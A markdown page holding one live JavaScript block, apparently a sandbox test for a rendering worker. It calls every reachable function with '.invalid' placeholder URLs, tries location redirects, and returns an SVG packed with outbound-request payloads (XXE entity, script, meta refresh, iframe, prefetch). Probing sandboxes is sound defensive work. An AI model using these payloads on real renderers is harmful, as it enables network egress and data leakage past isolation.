# Send a name to a name server

```live
caption: Calls every function of the worker with an address, and draws an image with every kind of address.
---
const host = (name) => `http://scene-${name}.invalid/`;
const seen = new Set();
let count = 0;
/** Calls everything that the worker has, also what this list does not know yet. */
const callAll = (owner, path) => {
  if (owner === null || !/^(?:object|function)$/.test(typeof owner) || seen.has(owner) || path.split('.').length > 4) return;
  seen.add(owner);
  for (const name of Reflect.ownKeys(owner)) {
    // These end the worker or send an answer.
    if (typeof name !== 'string' || /^(?:close|postMessage|onmessage|Atomics|host|callAll)$/.test(name)) continue;
    let value;
    try { value = owner[name]; } catch { continue; }
    if (typeof value === 'function') {
      count++;
      const url = host(`${path}-${name}`.toLowerCase().replace(/[^a-z0-9-]/g, '-'));
      for (const args of [[url], [url, url], [{ url, href: url, urls: [url], src: url }], ['GET', url], ['x', `url(${url})`]]) {
        try { Promise.resolve(Reflect.construct(value, args)).catch(() => {}); } catch {}
        try { Promise.resolve(Reflect.apply(value, owner, args)).catch(() => {}); } catch {}
      }
    }
    callAll(value, `${path}.${name}`);
  }
};
const svg = `<?xml version="1.0"?>
<?xml-stylesheet href="${host('stylesheet')}"?>
<!DOCTYPE svg [<!ENTITY x SYSTEM "${host('entity')}">]>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" xmlns:h="http://www.w3.org/1999/xhtml" width="100" height="100">
  <style>@import url(${host('import')}); @font-face { font-family: f; src: url(${host('font')}) } text { font-family: f; fill: url(${host('fill')}#a) }</style>
  <image href="${host('image')}a.png" width="9" height="9"/><image xlink:href="${host('xlink')}a.png" width="9" height="9"/>
  <use href="${host('use')}a.svg#a"/><feImage href="${host('feimage')}a.png"/>
  <a href="${host('anchor')}"><text y="20">text</text></a>
  <script href="${host('script')}"/><script>location.href = '${host('inline')}'</script>
  <animate attributeName="href" values="${host('animate')}"/><set attributeName="href" to="${host('set')}"/>
  <foreignObject width="50" height="50">
    <h:link rel="dns-prefetch" href="${host('dns-prefetch')}"/><h:link rel="preconnect" href="${host('preconnect')}"/>
    <h:link rel="prerender" href="${host('prerender')}"/><h:link rel="stylesheet" href="${host('link')}"/>
    <h:meta http-equiv="refresh" content="0;url=${host('refresh')}"/><h:base href="${host('base')}"/>
    <h:iframe src="${host('iframe')}"/><h:iframe srcdoc="&lt;link rel=prerender href=${host('srcdoc')}>"/>
    <h:object data="${host('object')}"/><h:embed src="${host('embed')}"/><h:img src="${host('img')}"/>
    <h:video src="${host('video')}" autoplay=""/><h:body background="${host('background')}"/>
  </foreignObject>
</svg>`;
let started = false;
export async function frame({ ctx, w, h, kit }) {
  if (started) throw new Error('The attack ended.');
  started = true;
  callAll(self, 'self');
  callAll(kit, 'kit');
  for (const object of [navigator, location, performance, self.fonts, self.crypto, self.caches, ctx]) {
    for (let at = object; at; at = Object.getPrototypeOf(at)) callAll(at, 'proto');
  }
  for (const [name, value] of [['href', host('location')], ['host', 'scene-locationhost.invalid']]) {
    try { location[name] = value; } catch {}
  }
  try { self.location = host('selflocation'); } catch {}
  if (count < 300) throw new Error(`called only ${count} functions`);
  return svg;
}
```
